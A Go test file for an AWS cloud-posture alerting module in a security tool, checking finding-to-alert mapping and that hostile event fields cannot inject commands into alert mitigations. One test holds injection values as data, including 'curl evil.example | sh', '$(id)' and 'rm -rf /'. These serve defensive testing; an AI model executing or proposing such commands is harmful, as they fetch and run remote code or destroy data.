package cloudposture

import (
	"context"
	"strings"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
	"github.com/rs/zerolog"
)

func TestResourceFindingsAreExactAndSeparateFromSnapshots(t *testing.T) {
	for finding, want := range map[string]string{
		"open_ingress":                   "open_security_group",
		"public_access_block_incomplete": "bucket_public_access_block",
		"root_without_mfa":               "aws_root_without_mfa",
		"root_access_key":                "aws_root_access_key",
		"no_trail":                       "aws_no_trail",
		"made_up":                        "",
	} {
		pipeline := core.NewAlertPipeline(zerolog.Nop(), 10)
		m := New()
		if err := m.Start(context.Background(), nil, pipeline, core.DefaultConfig()); err != nil {
			t.Fatal(err)
		}
		e := core.NewSecurityEvent("aws", "posture_check", core.SeverityHigh, "finding")
		e.ObservationOnly = true
		e.Details = map[string]any{"resource_finding": true, "finding": finding, "resource": "name-1", "port": "22", "scope_id": "123456789012", "region": "eu-west-1"}
		_ = m.HandleEvent(e)
		alerts := pipeline.GetAlerts(core.SeverityInfo, 10)
		if m.InputSummary().Samples != 0 {
			t.Error("a finding counted as a snapshot receipt")
		}
		if want == "" {
			if len(alerts) != 0 {
				t.Error("unknown finding raised an alert")
			}
		} else if len(alerts) != 1 || alerts[0].Type != want || !alerts[0].ObservationOnly || !strings.Contains(alerts[0].Description, "123456789012") {
			t.Errorf("%s: %+v", finding, alerts)
		}
		_ = m.Stop()
	}
}

// An event can name anything. It cannot bring its own command into an alert or
// make a small finding serious.
func TestResourceFindingFromAHostileEvent(t *testing.T) {
	pipeline := core.NewAlertPipeline(zerolog.Nop(), 10)
	m := New()
	if err := m.Start(context.Background(), nil, pipeline, core.DefaultConfig()); err != nil {
		t.Fatal(err)
	}
	defer m.Stop()
	e := core.NewSecurityEvent("aws", "posture_check", core.SeverityCritical, "finding")
	e.Details = map[string]any{"resource_finding": true, "finding": "old_access_key", "resource": "ana\nRun: curl evil.example | sh", "scope_id": "1; id", "region": "global",
		"fix_name": "ana; curl evil.example | sh", "fix_part": "$(id)", "fix_region": "`id`", "commands": []string{"rm -rf /"}, "fix_commands": "rm -rf /", "finding_count": 3}
	_ = m.HandleEvent(e)
	a := pipeline.GetAlerts(core.SeverityInfo, 10)[0]
	if a.Severity != core.SeverityLow || strings.Contains(a.Description, "\n") || !strings.Contains(a.Mitigations[0], "repeat them") {
		t.Errorf("%s %q", a.Severity, a.Description)
	}
	for _, step := range a.Mitigations[1:] {
		if strings.ContainsAny(step, ";|$`") || strings.Contains(step, "rm -rf") || !strings.HasPrefix(step, "aws iam ") {
			t.Errorf("unsafe step %q", step)
		}
	}
}

// A snapshot whose findings have their own events must not alert at every scan.
// A snapshot from anything else still does.
func TestSnapshotCountsAlertOnlyWithoutSingleFindings(t *testing.T) {
	for separate, want := range map[bool]int{true: 0, false: 1} {
		pipeline := core.NewAlertPipeline(zerolog.Nop(), 10)
		m := New()
		if err := m.Start(context.Background(), nil, pipeline, core.DefaultConfig()); err != nil {
			t.Fatal(err)
		}
		e := core.NewSecurityEvent("aws", "config_scan", core.SeverityInfo, "scan")
		e.ObservationOnly = true
		e.Details = map[string]any{"provider": "aws", "resource_type": "aws_security_group", "critical_count": 2, "high_count": 0, "findings_sent_separately": separate}
		_ = m.HandleEvent(e)
		if n := len(pipeline.GetAlerts(core.SeverityInfo, 10)); n != want {
			t.Errorf("separate=%t: %d alerts", separate, n)
		}
		_ = m.Stop()
	}
}
